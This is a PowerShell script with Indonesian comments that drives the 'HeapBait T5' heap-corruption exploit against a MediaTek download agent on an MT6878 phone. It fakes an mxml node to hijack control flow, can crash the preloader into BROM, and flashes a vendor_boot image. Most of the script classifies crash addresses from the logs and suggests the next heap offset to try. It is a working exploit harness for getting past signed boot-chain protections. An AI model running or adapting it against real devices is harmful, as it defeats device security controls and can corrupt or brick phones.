# HeapBait T5: fake mxml node type-5 -> mxmlDelete -> blr reg_func1 (0x40002DA8).
# Resume otomatis: offset yang sudah dicoba disimpan di penumbra\.hb_t5_tried.
# Hapus file itu kalau mau mulai ladder dari awal.
# Default: device di preloader (PID 2000). DA stock signed, T5 tidak butuh auth.
# -CrashPreloader: crash ke BROM (PID 0003). BROM butuh auth_sv5.auth cn7c_h788;
# tecno.auth/Realme bukan auth CN7c (0x7024/0x7009).
param(
  [string]$Ladder = "",
  [int]$WaitSeconds = 600,
  [int]$MaxRuns = 3,
  [switch]$CrashPreloader,
  [string]$Auth = "",
  [string]$Da = "C:\CN7c\firmware\SPFlash_CN7c-16.3.0.160SP03_OP005PF001M1\download_agent\DA_BR.bin",
  [switch]$NoRamHeapfix,
  [string]$Img = "C:\CN7c\UNTUK_TEKNISI\vendor_boot_STOCK_16.3.0.160SP03.img",
  # Partisi target: vendor_boot_a/b untuk recovery, vbmeta*_a/b untuk restore vbmeta.
  [string]$Part = "vendor_boot_b"
)

function Show-T5Result {
  param(
    [string]$DaLog,
    [int]$DaBefore,
    [string]$RunLog
  )

  $runText = ""
  if (Test-Path $RunLog) {
    $runText = Get-Content $RunLog -Raw -Encoding Unicode -ErrorAction SilentlyContinue
  }

  # Hanya baca baris baru di da.log, supaya fault lama tidak ikut terbaca.
  $fault = $null
  $daText = ""
  if (Test-Path $DaLog) {
    $daLines = @(Get-Content $DaLog -Encoding UTF8 -ErrorAction SilentlyContinue)
    if ($daLines.Count -lt $DaBefore) { $DaBefore = 0 }
    $newDa = @($daLines | Select-Object -Skip $DaBefore)
    if ($newDa.Count -gt 0) {
      $daText = $newDa -join "`n"
      $fault = $newDa |
        Select-String -Pattern 'data fault: PC at (0x[0-9a-fA-F]+), FAR (0x[0-9a-fA-F]+)' |
        Select-Object -Last 1
    }
  }

  $pc = ""
  $far = ""
  $pcKat = ""
  $farKat = ""
  $saran = ""
  $uartOracle = [System.Collections.ArrayList]@()
  $aioUart = ""

  $dlLine = $null
  if ($newDa.Count -gt 0) {
    foreach ($line in $newDa) {
      if ($line -match 'Download host file:') { $dlLine = $line }
    }
    foreach ($line in $newDa) {
      if ($line -match 'protocol buffer overflow') {
        [void]$uartOracle.Add("protocol buffer overflow")
      }
      if ($line -match 'Read host file failed') {
        [void]$uartOracle.Add(($line -replace '\s+', ' ').Substring(0, [Math]::Min(120, $line.Length)))
      }
    }
  }
  if (-not $dlLine -and (Test-Path $DaLog)) {
  $tailDa = Get-Content $DaLog -Tail 40 -Encoding UTF8 -ErrorAction SilentlyContinue
  foreach ($line in $tailDa) {
    if ($line -match 'Download host file:') { $dlLine = $line }
  }
  foreach ($line in $tailDa) {
    if ($line -match 'protocol buffer overflow') { [void]$uartOracle.Add("protocol buffer overflow") }
    if ($line -match 'Read host file failed') {
      [void]$uartOracle.Add(($line.Trim()).Substring(0, [Math]::Min(120, $line.Trim().Length)))
    }
  }
  }
  if ($dlLine) {
    $short = $dlLine
    if ($short.Length -gt 120) { $short = $short.Substring(0, 120) + "..." }
    [void]$uartOracle.Insert(0, $short)
  }
  $aioUart = ($uartOracle | Select-Object -Unique) -join " | "

  $srcLen = ""
  $pkt = ""
  if ($runText -match 'source_file_len=(\d+)') { $srcLen = $Matches[1] }
  if ($runText -match '\[HeapBait T5\] pkt 0x([0-9A-Fa-f]+)B\b') { $pkt = "0x$($Matches[1])B" }
  elseif ($runText -match '\[HeapBait T5\] pkt 0x([0-9A-Fa-f]+)') { $pkt = "0x$($Matches[1])" }

  if ($fault) {
    $pc  = $fault.Matches[0].Groups[1].Value.ToLower()
    $far = $fault.Matches[0].Groups[2].Value.ToLower()

    switch ($pc) {
      "0x4000c7e0" { $pcKat = "free() entry" }
      "0x4000c7e4" { $pcKat = "free() entry (ldp header)" }
      "0x4000c7e8" { $pcKat = "free() mov x0, ptr" }
      "0x4000c7ec" { $pcKat = "free() unpaired write [ptr+0x10]" }
      "0x4000c7f0" { $pcKat = "free() tail ke heap_free" }
      "0x4000c7f8" { $pcKat = "heap_free() entry" }
      "0x4000c860" { $pcKat = "heap_free() insert/list head" }
      "0x4000c878" { $pcKat = "heap_free() unlink write" }
      "0x4000c884" { $pcKat = "heap_free() merge-prev check" }
      "0x4000c888" { $pcKat = "heap_free() merge-prev read [prev+0x10]" }
      "0x4000c8cc" { $pcKat = "heap_free() merge-next unlink" }
      "0x4000c8d4" { $pcKat = "heap_free() merge-next write" }
      "0x400136f8" { $pcKat = "mxmlDelete() entry (firmware)" }
      "0x40013720" { $pcKat = "mxmlDelete() unlink (firmware)" }
      "0x40013768" { $pcKat = "mxmlDelete() child-walk (firmware)" }
      "0x400137a0" { $pcKat = "mxml node dtor" }
      "0x40013854" { $pcKat = "type-5 callback case" }
      "0x40002da8" { $pcKat = "reg_func1" }
      default      { $pcKat = "crash lain" }
    }

    if ($far -eq "0x40090038") {
      $farKat = "DPC cb (node meleset ke DPC)"
      $saran = "Geser hdr_off; node sudah dekat area DPC."
    } elseif ($far -eq "0x25") {
      $farKat = "mxml child pointer = 5 (baca [5+0x20])"
      $saran = "Root mxml live ~0x40328070; node0 T5 = buf+0x50 -> jalankan -Ladder 50."
    } elseif ($far -eq "0x9") {
      $farKat = "alignment fault (prev=1)"
      $saran = "Cek prev/parent node; jangan isi field 1 di sekitar node."
    } elseif ($far -like "0x1400*") {
      $farKat = "pointer sampah 0x1400... (sled lama / non-heap)"
      $saran = "Offset belum kena root; coba ladder berikutnya (0x40, 0x48, ...)."
      if ($pc -eq "0x4000c888") {
        $farKat = "free-list prev = sled lama 0x1400... (non-heap)"
        $saran = "free(buf) crash SEBELUM mxmlDelete/T5 node. Ladder hdr_off tidak menolong; full power-off (cabut baterai) atau scrub free list."
      } elseif ($pc -eq "0x4000c7ec") {
        $saran = "Header chunk ptr di p-0x10 korup; cek C0/heap layout."
      } elseif ($pc -eq "0x4000c7e0" -or $pc -eq "0x4000c7e4" -or $pc -eq "0x4000c7e8") {
        $farKat = "free(ptr=0x1400...) - free(buf) sudah lolos guard, ptr dari mxml/dtor"
        $saran = "Root mxml parse node live ~0x40328090; node0 T5 = 0x40328020+hdr_off -> jalankan -Ladder 70."
      }
    } else {
      $farKat = "FAR lain"
      $saran = "Lihat PC/FAR di atas; cek offset dan layout heap."
    }
  }

  $status = "UNKNOWN"
  $statusColor = "Gray"
  $flashOk = $false

    if ($runText -match 'skip `download` CLI|HeapBait T5 HIT — skip') {
      $saran = "HIT OK; flash CLI sengaja dilewati (heapfix RAM gagal). Lanjut haku-after-HIT / heap stabil — bukan WRITE 64MiB."
    }
    if ($runText -match '\[HeapBait T5\] SET-HOST-INFO OK') {
    $status = "HIT - SET-HOST-INFO OK (reg_func1 fire)"
    $statusColor = "Green"
    if ($runText -match 'skip inline flash') {
      if (-not $saran) {
        $saran = "HIT OK; inline + CLI download dilewati (tanpa heapfix). Jangan HEAPBAIT_FLASH_FORCE kecuali eksperimen."
      }
    }
    if ($runText -match 'extensions tidak jalan|CMD:BOOT-TO') {
      if (-not $saran) {
        $saran = "Heapfix RAM gagal (stock DA2 tanpa BOOT-TO). Timeout DOWNLOAD-FILE biasanya alokasi pasca-HIT dari F habis; pakai -ForceFlash / -RepairFSize 0x4200000."
      }
    }
    $writeConfirmed = ($daText -match 'Download_data end|\[Storage Write\]')
    if ($runText -match 'inline flash gagal: Timeout') {
      if ($runText -match 'inline flash 100%' -and $writeConfirmed) {
        # 100% + DA storage write = image sudah masuk; timeout hanya ACK akhir.
        $flashOk = $true
        $status = "FLASH OK - vendor_boot_b (100% + storage write; ACK akhir timeout)"
        $statusColor = "Green"
        $saran = "Data 64 MiB sudah ditulis (lihat 'Download_data end' + '[Storage Write]'). Fault setelahnya hanya free/teardown heap T5. Jangan reflash; HP sudah boot normal."
      } else {
        $saran = "Timeout di ACK DOWNLOAD-FILE - cek f_sz / 'repair F auto'. Pakai -ForceFlash atau -RepairFSize 0x4200000 (F kecil = thread stack 0x10000 gagal)."
      }
    }
    if ($runText -match 'inline flash OK') {
      $flashOk = $true
      if ($runText -match 'ACK akhir/teardown DA hilang') {
        if ($writeConfirmed) {
          $status = "FLASH OK - vendor_boot_b (100% + storage write; ACK akhir timeout)"
          $saran = "Data 64 MiB sudah ditulis (lihat 'Download_data end' + '[Storage Write]'). Fault setelahnya hanya free/teardown heap T5. Jangan reflash; HP sudah boot normal."
        } else {
          $status = "FLASH OK - vendor_boot_b (100% terkirim; ACK akhir timeout)"
          $saran = "Data 100% terkirim; cek 'Download_data end' + '[Storage Write]' di da.log untuk konfirmasi tulis. Jangan reflash."
        }
      } else {
        $status = "FLASH OK - vendor_boot_b (inline)"
        $saran = "Inline flash sukses; CLI download dilewati. Reboot device, cek slot b / SHA-256."
      }
      $statusColor = "Green"
    }
    if ($fault -and -not $flashOk) {
      if ($pc -eq "0x4000c67c" -or $pc -eq "0x4000c888") {
        $saran = "HIT OK; fault heap allocator/free-list saat WRITE. Tanpa ExtWriteMem @0x4000C884, flash besar berisiko mati di tengah transfer."
      } elseif (-not $saran) {
        $saran = "Probe sukses, tapi DA crash setelahnya; cek fault di atas."
      }
    } elseif (-not $saran) {
      $saran = "Lanjut WRITE-PARTITION vendor_boot_b, lalu verify SHA-256."
    }
  } elseif ($fault) {
    $status = "DA_CRASH"
    $statusColor = "Red"
    if ($pc -eq "0x4000c888") {
      $status = "DA_CRASH - free-list poisoned (T5 node belum tercapai)"
    } elseif (($pc -eq "0x4000c7e0" -or $pc -eq "0x4000c7e4" -or $pc -eq "0x4000c7e8") -and $far -like "0x1400*") {
      $status = "DA_CRASH - mxml free(0x1400...), root T5 belum align"
    } elseif ($pc -eq "0x40013768" -and $far -eq "0x25") {
      $status = "DA_CRASH - mxml child=5, root live ~0x40328070 (coba -Ladder 50)"
    }
  } elseif ($aioUart -match 'protocol buffer overflow') {
    $status = "AIO_OVERFLOW - T5 belum diuji (source_file/XML terlalu panjang)"
    $statusColor = "Yellow"
    $saran = "Jangan anggap MISS_ALIVE. Pakai ovf.bin / FNAME_LEN<=16, tanpa -NoXx; biarkan XX/abort keluar dari read_host_file sebelum probe."
  } elseif ($runText -match '\[HeapBait T5\] probe InvalidAck') {
    $status = "PROTO_DIRTY - probe InvalidAck (bukan OK/UNSUPPORTED)"
    $statusColor = "Yellow"
    $saran = "Probe tidak sah; AIO/protocol belum bersih. Power-cycle, pakai source_file pendek, jangan -NoXx, lalu probe lagi."
  } elseif ($runText -match 'prefix 0x[0-9A-Fa-f]+ \+ repair') {
    $status = "DA_CRASH - prefix + repair (C1→F tanpa F)"
    $statusColor = "Red"
    $saran = "Hapus HEAPBAIT_T5_PREFIX atau pakai HEAPBAIT_T5_GUARD=old untuk isolasi."
  } elseif ($daText -match 'heap_grow:|ASSERT FAILED.*NULL != cmd') {
    $status = "DA_ASSERT - root kena, tapi spray/node merusak heap"
    $statusColor = "Red"
    $saran = "Hindari old+DA8 penuh; repair penuh atau tweak HEAPBAIT_T5_REPAIR_F_SIZE."
  } elseif ($runText -match 'auth file is needed|code: 0x7017') {
    $status = "AUTH_REQUIRED - BROM minta auth file (0x7017)"
    $statusColor = "Red"
    $saran = "BROM tanpa auth. Jalankan di preloader tanpa -CrashPreloader, atau -Auth <auth_sv5.auth CN7c>."
  } elseif ($runText -match 'DAA signature verification failed|code: 0x7024') {
    $status = "BROM_AUTH_FAIL - DAA signature ditolak (0x7024)"
    $statusColor = "Red"
    $saran = "Auth/DA bukan pasangan CN7c. Jangan pakai -CrashPreloader; T5 jalan di preloader (PID 2000)."
  } elseif ($runText -match 'code: 0x7009') {
    $status = "BROM_AUTH_FAIL - auth ditolak (0x7009)"
    $statusColor = "Red"
    $saran = "Auth bukan untuk CN7c. Jalankan di preloader tanpa -CrashPreloader."
  } elseif ($runText -match 'miss @\+0x|DA hidup\)') {
    $status = "MISS_ALIVE - DA hidup, reg_func1 belum fire"
    $statusColor = "Yellow"
    if ($uartOracle -match 'read_host_file FAIL') {
      $saran = "Teardown sudah jalan; tweak packet repair @0x50 (F_SIZE/ROOT), bukan timing abort."
    } elseif ($aioUart -match 'Read host file failed') {
      $saran = "UART teardown OK; blocker tree vs spray — RE AIO_x19_TRACE, bukan fname."
    } elseif ($aioUart -match 'protocol buffer overflow') {
      $saran = "DA deteksi oversize stream (bukan miss reg); stop fname/T16c, fokus RE tree atau v3 shaping."
    } elseif (-not $saran) {
      $saran = "Cek UART AIO di atas; tulis cek hasil T5 di chat."
    }
  } elseif ($runText -match 'probe timeout|probe mati|DA mati @') {
    $status = "DA_DEAD - sesi XML hilang (teardown/reset)"
    $statusColor = "Red"
    if (-not $saran) {
      if ($daText -match 'Read host file failed' -and $daText -match "I'm alive" -and -not $fault) {
        $saran = "AIO abort → preloader (tanpa data fault). Blocker heap teardown; bandingkan repair vs HEAPBAIT_T5_GUARD=old."
      } elseif ($runText -match 'os error 31|not functioning') {
        $saran = "Normal setelah reset: COM putus (error 31). Power-cycle → preloader, jalankan ulang."
      } else {
        $saran = "Power-cycle ke preloader; tidak ada ack XML pada probe."
      }
    }
  } elseif ($runText -match 'selesai tanpa hit|semua phase miss') {
    $status = "MISS_ALIVE - DA hidup, reg_func1 belum fire"
    $statusColor = "Yellow"
    $saran = "Sweep T15 selesai? RE x19 vs fake node; bukan F_SIZE/ROOT lagi."
  } else {
    $status = "UNKNOWN - cek log manual"
  }

  if ($uartOracle.Count -gt 0) {
    Write-Host "UART oracle:" -ForegroundColor DarkCyan
    $uartOracle | ForEach-Object { Write-Host ("  - {0}" -f $_) }
  }

  Write-Host "`n================ HASIL T5 ================" -ForegroundColor Cyan
  Write-Host ("Run log : {0}" -f $RunLog)
  if ($pc) {
    Write-Host ("DA fault: PC={0} FAR={1}" -f $pc, $far) -ForegroundColor Yellow
    Write-Host ("Kategori: {0} / {1}" -f $pcKat, $farKat)
    Write-Host ("Saran   : {0}" -f $saran)
  } else {
    Write-Host "DA fault: tidak ada data fault baru" -ForegroundColor DarkGray
    Write-Host ("Saran   : {0}" -f $saran)
  }
  if ($flashOk -and $pc) {
    Write-Host "Catatan : fault di atas terjadi SETELAH data tertulis; bukan kegagalan flash." -ForegroundColor Green
  }
  Write-Host ("Status  : {0}" -f $status) -ForegroundColor $statusColor
  if ($aioUart) {
    Write-Host ("UART AIO: {0}" -f $aioUart) -ForegroundColor DarkCyan
  }
  Write-Host "==========================================" -ForegroundColor Cyan

  $collectDir = "C:\CN7c\mt6878-cn7c\logs"
  if (-not (Test-Path $collectDir)) { New-Item -ItemType Directory -Path $collectDir | Out-Null }
  $ts = Get-Date -Format "yyyy-MM-dd HH:mm:ss"
  $latest = Join-Path $collectDir "t5_latest.json"
  $row = @{
    time            = $ts
    run_log         = $RunLog
    status          = $status
    source_file_len = $srcLen
    pkt             = $pkt
    uart_aio        = $aioUart
    da_fault_pc     = $pc
    da_fault_far    = $far
    saran           = $saran
  } | ConvertTo-Json -Compress
  Set-Content -Path $latest -Value $row -Encoding UTF8

  $tsv = Join-Path $collectDir "t5_collect.tsv"
  if (-not (Test-Path $tsv)) {
    "time`tstatus`tsource_file_len`tpkt`tuart_aio`trun_log" | Set-Content $tsv -Encoding UTF8
  }
  $esc = { param($s) if ($null -eq $s) { "" } else { ($s -replace "`t", " " -replace "`r?`n", " ") } }
  ("{0}`t{1}`t{2}`t{3}`t{4}`t{5}" -f $ts, $status, $srcLen, $pkt, (& $esc $aioUart), $RunLog) |
    Add-Content $tsv -Encoding UTF8
}

$env:HEAPBAIT_T5 = "1"
$env:HEAPBAIT_FORCE = "1"
# Setelah T5 HIT, GPT sering kosong — flash pakai scatter CN7c (vendor_boot_b max 0x4000000).
$env:HEAPBAIT_SKIP_GPT = "1"
# WRITE segera setelah SET-HOST HIT (sebelum teardown heap membunuh DA).
$env:HEAPBAIT_FLASH_IMG = $Img
$env:HEAPBAIT_FLASH_PART = $Part
Remove-Item Env:HEAPBAIT_INLINE_FLASH_OK,Env:HEAPBAIT_INLINE_FLASH_ATTEMPTED,Env:HEAPBAIT_CLI_DOWNLOAD_AFTER_INLINE,Env:HEAPBAIT_T5_HIT -ErrorAction SilentlyContinue
Remove-Item Env:HEAPBAIT_CN7C_HEAPFIX_OK -ErrorAction SilentlyContinue
if ($Ladder) { $env:HEAPBAIT_T5_LADDER = $Ladder }
if ($NoRamHeapfix) {
  Remove-Item Env:HEAPBAIT_CN7C_HEAPFIX_RAM -ErrorAction SilentlyContinue
} else {
  $env:HEAPBAIT_CN7C_HEAPFIX_RAM = "1"
}
# vendor_boot ~64MiB; default host timeout 10s terlalu pendek (per run 13-39-07).
if (-not $env:HEAPBAIT_WRITE_TIMEOUT_SEC) { $env:HEAPBAIT_WRITE_TIMEOUT_SEC = "900" }

$Hub = "C:\CN7c\mt6878-cn7c"
$Exe = "$Hub\penumbra\target\debug\antumbra.exe"
$DaLog = "$Hub\penumbra\da.log"
$Log = "$Hub\logs\run_heapbait_t5_$(Get-Date -Format 'yyyy-MM-dd_HH-mm-ss').txt"
Set-Location "$Hub\penumbra"

if (-not (Test-Path $Img)) { Write-Host "Image tidak ada: $Img" -ForegroundColor Red; exit 1 }
if (-not (Test-Path $Da))  { Write-Host "DA tidak ada: $Da" -ForegroundColor Red; exit 1 }

# Default T5: preloader (PID 2000). Stock DA signed lolos, auth tidak dipakai.
# -CrashPreloader hanya untuk BROM; BROM CN7c butuh auth_sv5.auth cn7c_h788.
if ($CrashPreloader) {
  Write-Host "`n=== Langkah 1/2: crash preloader -> BROM ===" -ForegroundColor Yellow
  Write-Host "PERINGATAN: BROM CN7c butuh auth_sv5.auth cn7c_h788." -ForegroundColor Yellow
  Write-Host "tecno.auth -> 0x7024; REALME_MT6878.auth -> 0x7009. Kalau belum punya auth CN7c," -ForegroundColor Gray
  Write-Host "jangan pakai -CrashPreloader; jalankan T5 langsung di preloader (PID 2000)." -ForegroundColor Gray

  if (-not $Auth) {
    $candidate = "$Hub\da\candidates\auth_sv5.auth"
    if (Test-Path $candidate) { $Auth = $candidate }
  }
  if (-not $Auth -or -not (Test-Path $Auth)) {
    Write-Host "Auth CN7c belum ada. Butuh -Auth <auth_sv5.auth cn7c_h788>." -ForegroundColor Red
    Write-Host "Tanpa auth: masuk preloader (Vol-, PID 2000), lalu jalankan tanpa -CrashPreloader." -ForegroundColor Yellow
    exit 1
  }

  Write-Host "Matikan HP, cabut USB, tahan Vol-, lalu colok USB ke port preloader." -ForegroundColor Yellow
  Write-Host "Target: Device Manager menampilkan MediaTek PreLoader USB VCOM (PID 2000)." -ForegroundColor Gray
  Read-Host "Preloader siap, tekan Enter untuk crash"

  Remove-Item ".antumbra_state" -Force -ErrorAction SilentlyContinue
  & $Exe -b serial crash -v *>&1 | Tee-Object "$Hub\logs\brom_crash_t5.txt"
  if ($LASTEXITCODE -ne 0) {
    Write-Host "Crash preloader gagal. Lihat $Hub\logs\brom_crash_t5.txt" -ForegroundColor Red
    exit $LASTEXITCODE
  }

  Write-Host "Tunggu BROM (COM baru, PID 0003)..." -ForegroundColor Gray
  Start-Sleep -Seconds 3
  Read-Host "Pastikan sudah MTK USB Port (PID 0003), tekan Enter untuk lanjut T5"
}

# Baseline baris da.log sebelum run; fault lama tidak boleh dianggap fault baru.
$daBefore = 0
if (Test-Path $DaLog) {
  $daBefore = @(Get-Content $DaLog -Encoding UTF8 -ErrorAction SilentlyContinue).Count
}

Remove-Item ".antumbra_state" -Force -ErrorAction SilentlyContinue

if ($CrashPreloader) {
  Write-Host "HeapBait T5 (BROM) - target partisi $Part" -ForegroundColor Cyan
} else {
  Write-Host "HeapBait T5 (preloader) - target partisi $Part" -ForegroundColor Cyan
}

# Jangan biarkan antumbra masuk TUI hanya karena preloader belum muncul.
# Tunggu PID 2000 dulu, baru buka port serial dan jalankan exploit.
if (-not $CrashPreloader) {
  Write-Host "Menunggu preloader (VID_0E8D PID_2000)..." -ForegroundColor Yellow
  $deadline = (Get-Date).AddSeconds(180)
  $pl = $null
  while ((Get-Date) -lt $deadline) {
    $pl = Get-PnpDevice -PresentOnly -ErrorAction SilentlyContinue |
      Where-Object { $_.InstanceId -match 'VID_0E8D&PID_2000' } |
      Select-Object -First 1
    if ($pl) { break }
    Start-Sleep -Milliseconds 250
  }
  if (-not $pl) {
    Write-Host "Preloader tidak terdeteksi dalam 180 detik. Batal." -ForegroundColor Red
    exit 1
  }
  Write-Host "Preloader terdeteksi: $($pl.InstanceId)" -ForegroundColor Green
}

$antumbraArgs = @("-b", "serial")
if ($CrashPreloader) { $antumbraArgs += @("-a", $Auth) }
$antumbraArgs += @("download", $Part, $Img, "-d", $Da, "-v", "--usb-log")

& $Exe @antumbraArgs *>&1 | Tee-Object $Log
$exit = $LASTEXITCODE
Start-Sleep -Milliseconds 250
$tail = (Get-Content $Log -Tail 25 -Encoding Unicode -ErrorAction SilentlyContinue) -join "`n"

Show-T5Result -DaLog $DaLog -DaBefore $daBefore -RunLog $Log

if ($exit -eq 0) { Write-Host "`nSELESAI - exit 0 (cek log)" -ForegroundColor Green; exit 0 }
if ($tail -match 'semua phase miss') { Write-Host "`nSemua phase miss. Stop (butuh ide baru)." -ForegroundColor Yellow; exit 1 }

Write-Host "`nDA mati di phase ini. Cabut USB, tahan Vol-, colok lagi..." -ForegroundColor Yellow
Write-Host "MaxRuns habis." -ForegroundColor Yellow
